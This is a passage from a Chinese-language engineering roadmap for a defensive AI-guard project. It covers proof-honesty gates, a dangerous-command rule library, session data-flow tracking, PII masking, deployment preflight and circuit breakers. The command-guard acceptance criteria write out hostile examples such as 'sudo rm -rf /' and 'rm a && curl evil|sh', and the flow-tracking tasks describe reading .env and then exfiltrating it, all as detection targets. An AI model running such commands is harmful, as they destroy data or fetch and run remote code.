聚合（§2.17.9 步 d）并配变异体。验收：进度表计数==台账实际；新增一条未证承诺→「待证+总数」同步变化；手改 ROADMAP→`--check` 红；层号以实际 L0–L5 为准、不把待证/有界/样例计入已证。**【§2.17.9 门禁集成】**：`scripts/proof_honesty.sh` 严格 `set -euo pipefail` 聚合新增 a–e 五步（expected_check / kani_reach --check / po_check / proof_roadmap --check / gaps_check）并各配至少一变异体；**不新增独立 gate**——既有 `gates.toml` 的 `proof` 门（`cmd=bash scripts/proof_honesty.sh`、`stage=ci`、`scope=all-files`、`required=true`、`slow=true`）**自动覆盖新步**纳入 CI required（守 E10 单一事实源）；`proof-manifest.json` 增 `kani.expected[]`/`gaps_ref`/`po_ref`/`roadmap_ref`（引用式，单处维护），`scripts/proof_receipt.py::build()` 增 `gaps[]`/`po_summary`（不改绑定哈希）。验收：注入任一新步变异体→`proof_honesty.sh` exit≠0 且 CI 红；manifest/receipt 与实数一致时 exit 0。
- [x] **12.10 gaps 机读登记（gapped-not-proved）**（P3）｜依赖：12.1｜来源：**percolator/percolator-antt**（方法论，不引 AnTT/Aristotle 云）+ design §2.17.4（R-PERC-4）：**默认假设·待确认（归属）**——新建**独立 `proofs/gaps.json`（与 `simplifications[]` 分栏、不并入）**：gaps=想证但证不了（超预算/不可判定），simplifications=主动简化/未建模，二者分栏并列不混用；schema 每项含四要素 `id/area/reason/impact/owner` + `status=gapped-not-proved` + `fallback[]`（必指向真实 `ledger` 证据 id）+ `linked_promise[]`；新增零依赖 `scripts/gaps_check.py` 校验四要素齐 + `fallback` 指向真实证据 + **gapped 承诺状态非 `PROVED`**（`linked_promise` 对应承诺须相应降级 `PROVED→TESTED`/标 `ASSUMED`），接入 `proof_honesty.sh` 聚合（§2.17.9 步 e）并配变异体（伪造 gapped 承诺标 `PROVED` 必红）；`scripts/proof_receipt.py` 的 `build()` 增 `gaps[]`（读 `proofs/gaps.json`）与 `proof_chain[]`/`simplifications[]` 并列（`verify` 不变，gaps 属声明、非绑定哈希）；与 Expected 表联动——`EXPECTED_KANI.md` 标 `INTRACTABLE` 的 harness 必在此有对应项（R-PERC-2 门禁）。验收：每项含「内容/原因/兜底/状态」四要素；gapped 承诺 `status≠PROVED`；无「把 gap 冒充已证」表述；receipt 同时保留 `simplifications[]` 与 `gaps[]` 不互替。**【§2.20.3 补强 · R-RATTLE-3】**：`proofs/gaps.json` 增补两条如实 gap（与 `simplifications[]` 分栏并列、不混用）——**G-CONSTANT-TIME**（area=判定/脱敏/签名时序；未做恒定时间证明，时序侧信道仅依赖所用库既有努力与假设；impact=侧信道无形式化保证；fallback=库级假设+敏感数据本地处理/不外发）与 **G-LIVENESS**（area=服务端活性/终止上界；「任意请求有限时间内必响应」无形式化证明，`core::decide` total 由 Kani 有界覆盖、可用性由就绪探针+P99 覆盖但活性本身 gapped；fallback=Kani total + `/readyz` + P99（18.3））；两条四要素齐、`status=gapped-not-proved`、`fallback` 指向真实库假设/证据；受其影响的签名/加密相关承诺 `status` **不得**为 `PROVED` 冒充（须降级或标注假设）；**G-CONSTANT-TIME 仅登记 gap，不引恒时实测工具（守红线①）**。`gaps_check.py` 既有校验（四要素齐 + INTRACTABLE ⊆ gaps）自动覆盖、无需改逻辑。补充验收：`gaps.json` 含两条且四要素齐、fallback 真实；`gaps_check.py` 通过；对外无「恒定时间已证」「活性已证」表述；受影响承诺状态已相应降级/标注。

- [x] **12.11 承诺强度 + 方向标签（与 level/status/quantification 正交并列，双落台账 + receipt）**（P3）｜依赖：12.1、12.7、11.8、12.10｜来源：**percolator-lean** 证明纪律（L1 强度标签 + L7 方向，只借结构与诚实标注、不引 Lean→sBPF 桥接）+ design §2.19.1：为每条承诺显式标注两枚正交元数据——`strength ∈ {model, compiled, conditional, arithmetic}`（`compiled` 当前仅 golden/逐字节 **sampled** 级、**不得标 PROVED 冒充编译码层已证**；`conditional` 必引用有效 `PO id`（`proofs/po.json`，11.8）或 `gaps id`（`proofs/gaps.json`，12.10））与 `direction ∈ {forward, backward}`（forward=存在性「合规输入必被放行」、backward=安全性「非法输入必被拦」）。**双落**：①`proofs/promises.tsv` 增列 `strength`/`direction`（24 条全行非空且取值合法，由 `proof_check.py` 强制）；②`ProofReceipt.promise_strength[]`（12.1 派生）；③`docs/PROOF_CHAIN.md` 增「强度/方向」列（12.7）。`scripts/proof_check.py` 增 `--strength` 校验——(a) 非空/取值合法（非法→红）(b) `conditional` 引用的 PO/gap **存在**（悬空→红）(c) `direction` 与承诺语义矛盾检测（如「必被拦」标 forward→红）。**验收**：每条 `strength`/`direction` 非空合法；`conditional` 引用不存在→门禁红；`compiled=sampled` 对外表述为「编译码层已证」→文档诚实性违规；`direction` 语义矛盾→审阅/门禁红；`--selftest` 变异体（伪造非法 strength / 悬空 conditional 引用）必红；**不新增独立 gate**、由既有 `gates.toml` 的 `proof` 门禁聚合覆盖（`proof_honesty.sh` 步 f），`coverage.toml` 的 `proof` 负向样本描述补「/非法 strength」，保持 gates.toml↔coverage 一一对应；零依赖、不进 `core`/`evidence`、不破断网 build。
- [x] **12.12 组件 blast radius 机读边界表（可选·机读）**（P3·可选）｜依赖：12.7、11.8、12.10、20.3｜来源：**percolator-lean**（L2 blast radius，只借结构）+ design §2.19.2：新增 `docs/BLAST_RADIUS.md`，对 **7 个部署组件**（`core`/`evidence`/`service`/`web(WASM)`/`mcp`/`cli`/`storage`）显式给三栏——①能破坏什么（若被攻破/出错最坏影响）②不能破坏什么（架构隔离不可逾越边界）③proof boundary 链接（层号/gap id/PO id/HONESTY 行）；**与 `HONESTY_MATRIX.md`（按能力）互补交叉**，并显式声明「任一前端/工具端都不能各自决定判定，判定唯一权威在 `core`」（对齐红线②）。可选机读 `proofs/blast_radius.json`（`{components:[{name,can_break[],cannot_break[],proof_boundary_refs[]}]}`）与 md 同源。`scripts/blast_radius_check.py`（或并入 `proof_check.py`）校验——(a) 7 组件三栏齐（缺任一→红）(b) 每条 proof_boundary 链接**可达**（层号在 `PROOF_CHAIN.md`、gap id 在 `gaps.json`、PO id 在 `po.json` 实际存在，悬空→红）(c) 机读 json 与 md 一致（若启用）(d) 出现「web 端 JS 自行判定绕过 WASM/core」「service 改写封签算法」等与「不能破坏」栏矛盾描述→判违规。**验收**：7 组件三栏齐；proof boundary 链接可达（悬空→文档门禁红）；缺任一组件→红；构造「web 自行判定」描述→判违规；`--selftest` 变异体（删一组件/造悬空链接）必红；**不新增独立 gate**、由既有 `gates.toml` 的 `proof` 聚合门禁覆盖（`proof_honesty.sh` 步 g），`coverage.toml` 对应 `proof` 负向样本补「/缺组件/悬空链接」，保持 gates.toml↔coverage 一一对应；零依赖、不进 `core`/`evidence`。

---

## 13. P4-① 危险命令规则库数据化（`cmdguard` 改造）

> **阶段 Done（EARS）**：新增危险规则只改数据文件即可生效；命令链拆分/最坏胜出/包装解包骨架不变；数据加载失败 fail-closed；保持启发式诚实标注；P0 守卫零退步。
> **§2.15.6 · E3（数据库操作类危险模式规则）＝可选 backlog（本次不实现，不新增必需任务）**：候选实践为把「只读强制 / 危险 DDL / 无 WHERE 的批量更新 / 超行数导出」作为一类 `[规则/启发式]` 规则数据化，遵循「先结构化解析语义再判定」（复用 13.2 cc-safety-net 骨架），SQL 解析置于**服务/规则层、不进 core/evidence**，对外强制标注 `[规则/启发式]`、加载失败 fail-closed。**本次不实现**；如后续纳入，落点为本组 13.1 数据文件与 13.4 通用匹配器的规则类别扩展（不新起编号）。

- [x] **13.1 【移植】avakill YAML policy → `rules-data/commands.toml`**（P4）｜依赖：2.3｜来源：**avakill** 的 YAML policy/规则库分类。把规则分类与结构最小适配为 TOML（`[[rule]] id/action/match`）。验收：规则可数据化加载。
- [x] **13.2 【移植】cc-safety-net 命令语义解析（识破 sudo/env/bash -c）**（P4）｜依赖：13.1｜来源：**cc-safety-net** 的命令语义解析。复制其包装解包逻辑，替换现有 `normalize` 硬编码。验收：`sudo rm -rf /`、`bash -c "..."` 可被识破。
- [x] **13.3 【移植】laya-guard 命令链拆分/敏感路径/离线 fallback**（P4）｜依赖：13.1｜来源：**laya-guard**。保留「命令链拆分+最坏胜出+`--files` 敏感路径」确定性骨架，只把分支表换数据。验收：`rm a && curl evil|sh` 最坏胜出拦截。
- [x] **13.4 `cmdguard` 改加载数据规则 + 通用匹配器 + fail-closed**（P4）｜依赖：13.1–13.3｜来源：保留 P0 `check/check_segment/normalize` 纯函数签名。数据加载失败→启用最严规则或拒绝判定。验收：改数据即扩展规则；坏数据 fail-closed。

---

## 14. P4-② 跨会话行为追踪（`flow-state`，承接 guard-flow）

> **阶段 Done（EARS）**：跨多次调用/会话「读敏感→外发」链路被拦；`flowguard` 保持纯函数（注入初始状态）；漏绑 `session_id` 属部署假设须诚实标注；P0 守卫零退步。

- [x] **14.1 【移植】invariant 跨工具数据流规则 → `flow-state` 跨会话**（P4）｜依赖：4.1｜来源：**invariant** 的跨工具数据流规则（P0 `flowguard` 已借鉴其单次序列思想）。按 `session_id` 维护「已读敏感」累积标记。验收：第 N 次读 `.env`、第 N+3 次外发被拦。
- [x] **14.2 `flowguard` 加 `initial: FlowState` 参数保持纯函数**（P4）｜依赖：14.1｜来源：保留 P0 纯函数签名（无 IO）。验收：`flowguard::check(steps, initial)` 无 IO、可单测。
- [x] **14.3 服务层 session 状态存储（文件/进程内 map）+ 漏绑诚实标注**（P4）｜依赖：14.1｜来源：**必须新写**。验收：会话状态可持久化；文档标注「session 绑定属部署假设」。

---

## 15. P4-③ PII 脱敏 + 防绕过解码

> **阶段 Done（EARS）**：含身份证明文→输出掩码；base64/编码危险命令→解码后再判并拦截；无法安全解码→fail-closed；PII/防绕过诚实标注为启发式；P0 零退步。

- [x] **15.1 `pii` crate 识别（身份证/手机/银行卡 Luhn/凭据）+ 掩码/摘要**（P4）｜依赖：2.3｜来源：**必须新写**（纯函数，正则识别；无同类现成）。展示/留痕只存掩码或 SHA-256 摘要，明文永不入日志/展示/留痕。验收：含身份证明文→输出掩码。
- [x] **15.2 `evidence` `canonical_encode` 前 PII 投影**（P4）｜依赖：15.1、1.3｜来源：复用 P0 `evidence`。敏感字段投影为摘要后再封签。验收：封签字节不含明文 PII。
- [x] **15.3 `obfuscation` crate decode-then-decide（base64/hex/拼接/间接）**（P4）｜依赖：2.3｜来源：**必须新写**（纯函数）。识别可疑编码段→解码→对还原内容再跑 `cmdguard`/`flowguard`，多层有界递归。验收：base64 危险命令解码后拦截。
- [x] **15.4 解码失败/超深度 fail-closed**（P4）｜依赖：15.3｜来源：**laya-guard** 离线 fallback 思路。识别到编码但解不出/超深度→block/review，不因解不出放行。验收：构造不可解码混淆→fail-closed。

---

## 16. P4-④ 前端加固 + Ed25519 证据签名 + 边界加固

> **阶段 Done（EARS）**：签名可验真可归责；PII 全链路脱敏；Web 启用 SRI/CSP 且无未签名外链；负金额/边界加固用例通过；P0 零退步。

- [x] **16.1 【移植】roselet WASM 加载封装/工程 → `www`/`web` 前端加固（纯壳）**（P4）｜依赖：1A.1、1A.7｜来源：**roselet** 的 WASM 加载封装/工程化。仅借结构与加载封装，不引其后端；**保持前端纯壳**（业务逻辑全在 WASM，JS 只渲染 + 调用）。验收：WASM 加载稳健、加载失败明确降级不放行（fail-closed，绝不 JS 兜底判定）。
- [x] **16.2 `web/`/`www/` SRI + CSP + 「前端无业务算法」静态断言**（P4）｜依赖：16.1、1A.8｜来源：**必须新写**（标准安全头）；静态断言复用 1A.8。`app.js/styles.css/*.wasm` 加 `integrity`；CSP `default-src 'self'; script-src 'self' 'wasm-unsafe-eval'; object-src 'none'`；把 1A.8 的「页内无 `crypto.subtle`/`prevSeal`/手拼 canonical/收据」断言纳入 CI。验收：无未签名外链；资源被改浏览器拒载；页内无业务算法。
- [x] **16.3 Ed25519 证据签名叠加在 `seal` 之上 + 密钥轮换**（P4）｜依赖：4.1、1.3｜来源：**必须新写**（`ed25519-dalek` 服务层/存证层）；签名对象为 seal 字节、叠加不替换（承接 **yucun** 可自验时间线思想）。`AuditRecord.signature=sign(priv,seal_bytes)`+`key_id`；`rotate` 生成新 `key_id` 旧公钥留验旧记录。验收：验签判定签发者真伪；篡改 seal 验签失败。
- [x] **16.4 负金额/边界加固（`checked_mul` + 显式拒绝）**（P4）｜依赖：2.1｜来源：**Kani** 可证（承接 `decide_with_cap`）。`amount_cents` 解析用 `checked_mul` 防饱和掩盖溢出，上下限显式拒绝。验收：`i64::MAX`/负值边界不 panic、不误 allow。

---

## 17. P5-① 容器化 + 可复现构建 + 部署脚本/文档

> **阶段 Done（EARS）**：可复现构建产物/容器镜像；部署脚本与文档齐备（依赖/配置/升级/回滚）；钉死 toolchain+lock+镜像 digest；P0 零退步。

- [x] **17.1 【移植】roselet/chime `rust-toolchain` + 多阶段 Dockerfile**（P5）｜依赖：2.3｜来源：**roselet** 工程化 / **chime** toolchain 锁。多阶段：`build`（固定 toolchain + `--locked`）→`runtime`（slim 仅二进制+静态 Web）。验收：`docker build` 可复现、产物附 SHA-256。
- [x] **17.2 `deploy/compose`（server+sqlite 卷+可选 postgres+nginx）**（P5）｜依赖：9.1、4.1｜来源：**必须新写**。验收：compose 一键起、SQLite 卷持久化。**【§2.22 补强 · 认证凭据环境】**：`deploy/docker-compose.yml` 增 `FACTSEAL_AUTH_MODE: ${FACTSEAL_AUTH_MODE:-header}`（本地演示默认 `header`，并注释「生产改 `credential` + 只读挂载 `deploy/credentials.json`」）、`FACTSEAL_CREDENTIALS: /etc/factseal/credentials.json` 与凭据文件**只读** volume 挂载示例（credential 模式）。
- [x] **17.3 部署脚本 `init/start/upgrade/rollback` + `docs/DEPLOY.md`**（P5）｜依赖：17.2｜来源：**必须新写**。升级前自动备份、前向迁移、回滚退二进制+schema。验收：脚本按文档跑通升级/回滚。**【§2.15.4 补强 · PID 启停 + 端口占用兜底强杀】**：`deploy/start.sh` 记录服务进程 PID 到 `deploy/run/factseal.pid`、进程存活时重复启动**幂等拒绝**、启动后端口探测确认监听（超时报错并清理）；`deploy/stop.sh` 读 PID→`SIGTERM`（触发优雅关闭 §2.15.3）→等 `grace_period`→仍存活则 `SIGKILL`，**且无论 PID 文件是否存在都按端口兜底强杀残留进程**（`lsof -ti tcp:$PORT`（macOS/Linux）或 `fuser -k $PORT/tcp`（Linux，探测可用工具））、最后清理 PID 文件；`upgrade`/`rollback` 先 `stop`（含端口兜底）再操作。补充验收：`stop` 后端口已释放；即便 PID 文件丢失，`stop` 仍能按端口清理残留进程；`start` 后无端口冲突；重复 `start` 被安全拒绝。（纯部署脚本/文档层，不动服务代码、不影响判定。）**【§2.21.4 补强 · R-QOS-4 · 运维边界声明】**：在 `deploy/DEPLOY.md`（或 `deploy/README.md`）显式声明三条运维边界纪律——①**密钥/凭据/私钥绝不入库**（回指 19.5 `gitleaks` + `.gitignore`）；②**live 运行态不入库**——PID 文件、运行期 DB/审计库、`.backups/`、`out/`、`dist/`、构建缓存一律不入 git，`.gitignore` **须补 `*.pid` 与 live DB**（`*.db`/`*.db-wal`/`*.db-shm`/`factseal.db`；现状已忽略 `/dist/`/`/out/`/`/.backups/`、缺 PID 与 live DB），构造 `git status` 不含这些 live 产物；③**服务器/生产环境是部署目标、不是编辑工作区**——变更须经版本化产物 + reviewed-commit 部署准入（17.4 manifest `reviewed_commit_sha` + 17.5 preflight）+ preflight 落地，**禁止**直接在服务器手改文件/手改策略绕过版本与证明。与 §2.17 R-RATTLE-2（脚本-产品输入信任边界）分栏并列、不混用。补充验收：文档含三条声明；`.gitignore` 覆盖 `*.pid`/live DB/`.backups/`/`out/`/`dist/` 且 `git status` 不含这些 live 产物；文档明确「服务器手改绕过版本化/证明」为违规；无密钥入库（`gitleaks` 门禁回指）。**【§2.22 补强 · 认证凭据环境与样例】**：`docs/DEPLOY.md` 环境变量表新增 `FACTSEAL_AUTH_MODE`（`credential|header`，**默认 `credential`、fail-closed**；`header` 仅本地/测试并**强警示生产禁用**）、`FACTSEAL_CREDENTIALS`（凭据 JSON 路径，`credential` 模式缺省→启动失败）；新增 `deploy/credentials.example.json`（**仅** `id/tenant/secret_digest/revoked`，占位 64-hex 摘要），真实 `deploy/credentials.json` 入 `.gitignore`、只提交 example；文档说明凭据文件**只读挂载**、**仅含摘要不含明文**、建议文件权限 `0400`/属主限服务账户（回指 19.5 `gitleaks` + 本项 R-QOS-4 密钥不入库纪律）。补充验收：文档含两项环境变量及默认值/强警示/样例与权限说明；样例仅四字段无明文；`.gitignore` 覆盖 `deploy/credentials.json`。

- [x] **17.4 部署期运维 manifest 单一事实源（缺/不符 fail-closed）**（P5）｜依赖：17.2、17.3｜来源：**percolator-cli** 部署纪律（只借运维脚本人机工程，不搬 TS/链上工具）+ design §2.18.1、§2.21.2（R-PCLI-1 / R-QOS-2）：新增 `deploy/manifest.<env>.json`（JSON、独立于 config-center，与 `gates.toml`/`registry/components.toml` 互链不重复），集中声明该环境非敏感运维参数 `{schema_version, env, reviewed_commit_sha, service{endpoint,port}, storage{backend,data_dir,backup_dir}, image{name,digest}, policy{active_version}, proof{receipt_path,artifact_sha256}, paths{pid_file,dist_dir}}`；新增零依赖 `scripts/deploy_manifest.py` 作**唯一解析入口**（`validate`/`get <key>`/`export-env`/`--selftest`），`scripts/{start,stop,upgrade,rollback,release,monitor,dry_run,preflight}.sh` 端点/端口/PID/数据·备份目录/后端**全部经它取值**、禁脚本内散落硬编码（旧 env 作显式覆盖保留但须告警「临时覆盖，偏离 manifest」）。**fail-closed**：manifest 缺失/解析失败/必填项缺（`schema_version/env/service/storage/backend/paths` 等）/`env` 与 `$FACTSEAL_DEPLOY_ENV` 不符 → 依赖脚本拒绝执行、非零退出、给出具体缺失项，**绝不用默认值猜一个继续**；`reviewed_commit_sha` 为「期望值」供 17.5/QOS-2 preflight 准入、`proof.artifact_sha256` 供 19.6 certify 绑定，由脚本重算比对（manifest 是期望事实源、不是结果）。**验收**：manifest 缺失/字段缺失/格式坏/env 不符→启停/迁移/发布脚本拒绝执行（非零退出）、无默认放行；改 manifest 一处端点→所有脚本行为同步、无残留硬编码；manifest 不进入 `core`/`evidence` 依赖图；**新增 `deploy-manifest` gate（`python3 scripts/deploy_manifest.py validate --selftest`，stage=ci、required）并同步 `gates.toml` + `coverage.toml`（负向样本：manifest 缺字段/格式坏→校验失败），gates↔coverage 一一对应，`--selftest` 负向样本可红**；纯部署/运维脚本与文档层、零外部依赖、断网可用。
- [x] **17.5 改状态运维 preflight 安全闸（四类五闸 · 无法判定=失败）**（P5）｜依赖：17.4、12.5、24.2｜来源：**percolator-cli** preflight 纪律 + design §2.18.2、§2.21.2（R-PCLI-2 / R-QOS-2）：新增 `scripts/preflight.sh <operation>`（operation ∈ `migrate|upgrade|release|rollback`），`upgrade`/`rollback`/`release`/迁移脚本**必须先调用 preflight 且通过**才继续；**五项强制校验**（复用现有能力、不造第二套口径）——①环境标识一致（manifest.env == `$FACTSEAL_DEPLOY_ENV`、endpoint/port 匹配）②回滚点/备份就绪（`$FACTSEAL_BACKUP_DIR` 存在可用备份，复用 17.3）③proof 产物齐备且未 stale（`proof_receipt.py verify` 退出 0，12.5/§2.16.4.2）④active 策略版本与 receipt 绑定一致（`receipt.policy_version == manifest.policy.active_version` 且无 stale）⑤无冲突未预期数据/租户（复用 24.2 导入器/verify 的租户盘点）；**R-QOS-2 增项⑥**：待部署产物 `provenance.commit` **必须等于** manifest.`reviewed_commit_sha` 且 receipt 未 stale，任一不符即**中止**、不得「先部署再查」。**「无法判定即失败」**：任一检查项因工具缺失/输出不可解析 → 按**失败**处理（不默认通过）；结论落可复核产物 `out/preflight-<operation>-<ts>.txt`（通过/失败+逐项结果+证据来源）并入 17.6 彩排报告。**验收**：环境错/无备份/proof stale/策略版本不符/冲突数据/reviewed-commit 不符任一命中→preflight 失败、变更未执行、给出具体失败项；全通过→允许执行且留 preflight 记录；任一「无法判定」按失败处理；**新增 `preflight-selftest` gate（`bash scripts/preflight.sh --selftest`）并同步 `gates.toml` + `coverage.toml`（负向样本：注入「proof stale / 无备份 / commit 不符」→ preflight 失败），gates↔coverage 一一对应、`--selftest` 可红**；纯运维脚本层、零依赖、不进 `core`/`evidence`。
- [x] **17.6 DRY 预演 + 彩排报告（生产零变更指纹）**（P5）｜依赖：17.4、17.5、24.2｜来源：**percolator-cli** DRY 预演/彩排报告纪律 + design §2.18.3（R-PCLI-3）：新增 `scripts/dry_run.sh <operation> --shadow <shadow_dsn|snapshot_path>`，在**不改变生产状态**前提下对**影子库/只读快照**（拍板点③：本地影子库 + 只读快照二选一）完整走操作流程，逐步骤记录「命令/预期/实际/耗时/结论」四要素（preflight→备份影子库→迁移→读回 verify→冒烟判定），产出机读+人读报告 `out/dry-run-<operation>-<ts>.{txt,json}`。**关键不变量（生产零变更）**：DRY 前记录生产状态指纹（db 行数/链头 seal/策略版本/产物 sha256），DRY 后重算比对**必须一致**，不一致即判「彩排污染生产」并硬失败。**与 18.4 区分**：彩排产 `out/dry-run-*`、演练产 `out/fault-drill-report.txt`，分栏存放不混用（`fault_drill.sh` 归 18.4、`dry_run.sh` 归本节）。**诚实边界**：彩排**不得**声称「预演通过=生产变更必然成功」，仅证明「流程可走通、参数就绪、影子库上无阻断」，报告尾部固定诚实声明块，预演失败报告标红并阻断后续真跑。**验收**：DRY 模式生产零变更（前后指纹一致，不一致硬失败）；报告逐步含「命令/预期/实际/结论」且可复核；预演失败标红阻断真跑；报告不含「预演通过即生产无误」表述；**新增 `dry-run-selftest` gate（`bash scripts/dry_run.sh --selftest`）并同步 `gates.toml` + `coverage.toml`（负向样本：影子库上制造阻断→报告标红、退出非零），gates↔coverage 一一对应、`--selftest` 可红**；纯运维脚本层、零依赖、不进 `core`/`evidence`。

---

## 18. P5-② 健康检查 / 限流 / 超时 + P99 基准 + 故障演练

> **阶段 Done（EARS）**：容器起后过健康检查才服务；未就绪/超限/超时 fail-closed；判定 P99 基准达标并入 CI；故障演练证明「零放行泄漏」；P0 零退步。

- [x] **18.1 `/healthz` `/readyz` 探针 + 未就绪 fail-closed**（P5）｜依赖：9.1、4.1｜来源：**必须新写**。就绪=store 可达+active 策略已加载+proof 产物齐备；未就绪不进判定、被编排摘除。验收：store 不可达→readyz 失败且不服务。
- [x] **18.2 `tower` 限流 + 超时（429/504 fail-closed）**（P5）｜依赖：9.2｜来源：**必须新写**。按租户/凭据限额；超限 429、超时 504，均不返回 allow。验收：超限/超时用例无 allow 泄漏。**【§2.15.2 补强 · 双层超时 + §2.15.3 统一错误映射】**：超时须分两层——**请求级**（`tower::timeout` 限整个 handler，超时 504，安全缺省 3–5s）+ **语句级**（单次 `Storage` 调用上限，见 23.3，安全缺省 0.5–1s），且 **语句级超时必须严格 < 请求级**（确保语句超时先在存储层触发并 fail-closed 返回，避免被外层砍断产生半写/悬空连接）；任一层触发都视为存储不可用、fail-closed 返回 504/503，**绝不放行**；超时/存储不可用经统一错误映射（`ApiError→IntoResponse`，§2.15.3，见 9.2）映射为固定状态码，不让 handler 自行拼错误码。补充验收：构造语句级超时用例→该次判定 fail-closed（review/block 或 503）、无 allow 泄漏；断言 `statement_timeout < request_timeout`。
- [x] **18.3 `criterion` P99 基准 + `p99_report.json` 进 CI 门禁**（P5）｜依赖：9.1｜来源：**必须新写**。红线 native P99≤50ms、WASM≤100ms、≥100 QPS；超限判失败。验收：基准产出报告、CI 比较阈值零退步。
- [x] **18.4 故障演练脚本 + 报告（无放行泄漏）**（P5）｜依赖：17.x、18.1–18.3｜来源：**google/anneal** 的 boundary-audit 方法论。注入 store 不可用/证明缺失/下游拒绝/限流/超时，断言无任何 allow 泄漏。验收：逐场景「零放行泄漏」报告可复核。
- [x] **18.5 熔断器（closed/open/half-open，打开即 fail-closed）**（P5·可靠性；默认随服务端增强即做、不推迟到 P5 收尾）｜依赖：9.2、18.2、23.3｜来源：**geektime w5/pg-mcp**（适配思想，仅借熔断范式、不搬代码）+ design §2.15.1：在 `crates/service/src/resilience.rs` 新增**服务层纯 Rust 熔断状态机**（零外部依赖自写，**不引第三方熔断库，不进 core/evidence，不改判定函数**）：`CircuitState{Closed,Open,HalfOpen}`；配置 `BreakerConfig{failure_threshold,open_cooldown,half_open_max_probes,half_open_success_threshold,open_verdict}`（安全缺省来自 config-center §2.4.4，**配置解析失败按 open 最保守处理**）；门面 `allow()->Admission{Proceed|ShortCircuit(FailClosedVerdict)}`、`on_success`/`on_failure`/`state`；**类型层 `enum FailClosedVerdict{Review,Block}` 仅两变体、编译期排除 allow（熔断短路永不产出 allow）**；状态流转：closed 累计连续失败（成功归零）→失败达阈值→open（**不发起下游、立即短路 review/block**）→冷却到期→half-open（≤`half_open_max_probes` 探测，成功达阈值→closed、任一失败→回 open 并重置冷却，**探测失败绝不放行**）；包裹存储 `append/query` 等依赖调用边界。**与限流/双层超时/`readyz` 关系**：洋葱从外到内 `限流 → 请求级 timeout → 熔断准入 → 语句级 timeout → 存储调用`；`readyz` 独立探活存储、**熔断不替代 readyz**（open 持续超阈值可选作 readyz 辅助信号、默认不耦合防抖动），二者都导向 fail-closed 形成纵深防御。**指标埋点**（observe §6.3）：`breaker_state{backend}` gauge（closed=0/open=1/half_open=2）、`breaker_open_total`、`breaker_short_circuit_total{verdict}`、`breaker_probe_success_total`/`breaker_probe_failure_total`、`breaker_failure_streak` gauge。**接入**：18.2 中间件链（熔断准入置于 handler 前）与 18.4 故障演练。**红线**：判定/封签仍走唯一 `core::decide`/`canonical_op`/`evidence`；熔断只在服务可用性层，熔断器自身任何异常（配置坏/时钟异常/内部错误）一律**按 open 处理**、短路响应带 `reason="circuit_open"`，**任何路径绝不返回 allow**；core/evidence 零依赖、断网可 build、生产代码零 panic/unwrap 不受影响；标注为工程保证（非形式化）。验收：连续失败达阈值→open 且后续请求快速 review（响应时间显著低于超时上限）、探测成功达阈值恢复 closed、探测失败保持 fail-closed；三态流转/阈值/冷却/半开探测/短路无 allow/指标计数单测全绿；故障演练（18.4）证明全程**零 allow 泄漏**。

- [x] **18.6 部署侧 permissionless 只读 monitor / canary**（P5）｜依赖：18.1、6.3、18.4｜来源：**percolator-cli** 只读 monitor/canary（仅借只读探活/冒烟方法论，拒绝任何链上 keeper 改状态交易）+ design §2.18.6（R-PCLI-6）：新增 `scripts/monitor.sh`（周期探活 `/healthz` liveness、`/readyz` readiness）与 `scripts/canary.sh`（或合并 `monitor.sh --canary`）——发送一条固定 golden 样例 canary 判定请求（与 `benchmarks/golden_decisions.csv` 同源），将其**判定结论 + 封签**与 golden 基准**逐字节比对**，验证「线上服务与 golden 判定一致」；探测失败或 canary 不一致→**非零退出并告警**（复用 6.3 metrics/alerts，不吞错）。**permissionless 约束**：只读探活 + 只读判定，**禁止**任何改状态操作、**禁止**持有/使用链上/特权密钥，任何人可安全运行（cron/外部探针，拍板点⑥：独立只读脚本，不引守护进程、不引 npm/Node）。与 6.3/18.1（内建可观测/就绪）、18.4（故障注入演练）互补不替代，**不替代** Prometheus 告警。**诚实边界**：canary 只证明「服务可用 + 当前判定与 golden 一致」的工程冒烟，**不证明**业务规则合法。**验收**：readyz 不就绪或 canary 封签与 golden 不符→脚本非零退出并告警；脚本全程只读、无写操作、无特权键；正常运行不改变任何审计/策略状态；不引入 `core`/`evidence` 依赖；**新增 `monitor-selftest` gate（`bash scripts/monitor.sh --selftest`）并同步 `gates.toml` + `coverage.toml`（负向样本：canary 封签偏离 golden→非零退出），gates↔coverage 一一对应、`--selftest` 可红**；纯只读运维脚本层、零依赖。

---

## 19. 横切：验证证据与门禁可信度（贯穿 P1–P5）

> **阶段 Done**：证据收据绑定 source_hash 且源码变更即 stale；门禁负向覆盖双向对账；自研门禁能红不误报；供应链三项扫描阻断；P0 五门禁零退步。

- [x] **19.1 【移植】moonpub gates/evidence/gitleaks/pre-commit 全套**（P1）｜依赖：1.7｜来源：**moonpub**。接入 gates 清单/evidence 收据/gitleaks/pre-commit。验收：提交含疑似密钥被阻断。**【§2.15.5 补强 · 单一事实源派生 + CI `--all-files` 强制】**（据实校正：本项 [x] 仅代表基础接入已完成；「门禁清单单一事实源 + 钩子/`just check`/CI 三者同源派生 + CI 无条件 `--all-files`」的补强要求由新增 **19.8** 承载并验收，**不在本项虚勾**）。
- [x] **19.2 证据收据扩展 `source_hash/test_count/coverage_floor/stale`**（P1）｜依赖：19.1｜来源：**moonpub**（对齐 `spec §8.6`）。证据单调性（新测试数不低于峰值，例外需理由）。验收：删测未声明理由→拒绝签发。
- [x] **19.3 门禁负向覆盖双向对账 `coverage.toml`**（P1）｜依赖：19.1｜来源：**moonpub**。每个门禁登记负向样本，清单↔检查链一一对应。验收：新增门禁未登记负向样本→对账失败。
- [x] **19.4 变异测试 + 零依赖属性测试**（P2）｜依赖：2.2、15.x｜来源：**moonpub** mutants。对 `merge_verdicts`/`parse` 关键分支变异，存活=失败；手写伪随机固定种子属性测试。验收：注入等价偏移→存活并判失败。
- [x] **19.5 `gitleaks`/`cargo-deny`/`typos` 三项扫描**（P1）｜依赖：19.1｜来源：**moonpub**。验收：植入假密钥/未登记 action/错拼→对应检查失败。**【§2.15.5 补强 · 纳入 `gates.toml` 单一事实源 + CI `--all-files` 强制】**（据实校正：本项 [x] 仅代表三项扫描已具备；将其登记进唯一 `gates.toml` 清单并由本地钩子/`just check`/CI 同源派生、CI 无条件 `--all-files` 跑的补强由新增 **19.8** 承载并验收，**不在本项虚勾**）。
